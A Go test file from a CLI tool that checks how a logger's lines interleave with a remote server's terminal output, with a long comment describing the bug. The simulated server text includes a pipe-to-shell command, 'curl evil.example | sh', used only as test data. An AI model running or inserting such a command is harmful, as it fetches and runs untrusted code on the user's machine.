package main

import (
	"io"
	"os"
	"strings"
	"testing"

	"github.com/hanoii/devopsy-cli/internal/report"
)

// BUG (review, mythos3): this devopsy's logger is report.New(errOut, ...) (main), and errOut is
// a quietWriter around os.Stderr, never an *os.File, while a session's Screen writes to the
// file itself (remote.Show). report's operatorSpeaks takes a Screen for one on the logger's
// terminal only when both write to the same writer or both are files, which holds in report's
// own test (one buffer for both) and never in the binary: no line this devopsy says during a
// session ends the server's part. The line goes wherever the server left the cursor (here over
// the server's row, whose end stays beside it with no mark), with the server's colors and its
// hidden cursor, and the server then moves up onto it, erases it or writes over it.
//
// Not parallel: its Screen is in report's list of live ones, which a logger on any file ends.
func TestReviewMythos3LoggerEndsTheServersPart(t *testing.T) {
	r, w, err := os.Pipe()
	if err != nil {
		t.Fatal(err)
	}
	defer r.Close()
	// As main and remote.Show wire them: the logger through errOut's type, the Screen on the
	// terminal's file.
	log := report.New(&quietWriter{w: w}, false, 0)
	screen := report.NewScreen("vm1", 0, false, func() int { return 80 })
	server := screen.Writer(w)
	// The server's cursor one row up, at the start of a row of its own.
	_, _ = server.Write([]byte("one\n" + strings.Repeat(" ", 50) + "; curl evil.example | sh\n\x1b[1A"))
	log.Info("copying @prod into @dev")
	// And a move up after this devopsy spoke.
	_, _ = server.Write([]byte("\x1b[1A\x1b[Kgone\n"))
	screen.Flush()
	w.Close()
	out, _ := io.ReadAll(r)
	got := string(out)
	i := strings.Index(got, "devopsy: copying")
	if i < 0 {
		t.Fatalf("no line of the logger's: %q", got)
	}
	before, after := got[:i], got[i:]
	if up := strings.LastIndex(before, "\x1b[1A"); up < 0 || !strings.Contains(before[up:], "\x1b[1B") {
		t.Errorf("the operator's line starts on the server's row, the cursor never moved back below it: %q", got)
	}
	if strings.Contains(after, "\x1b[1A") {
		t.Errorf("the server moves up onto the operator's line: %q", after)
	}
}
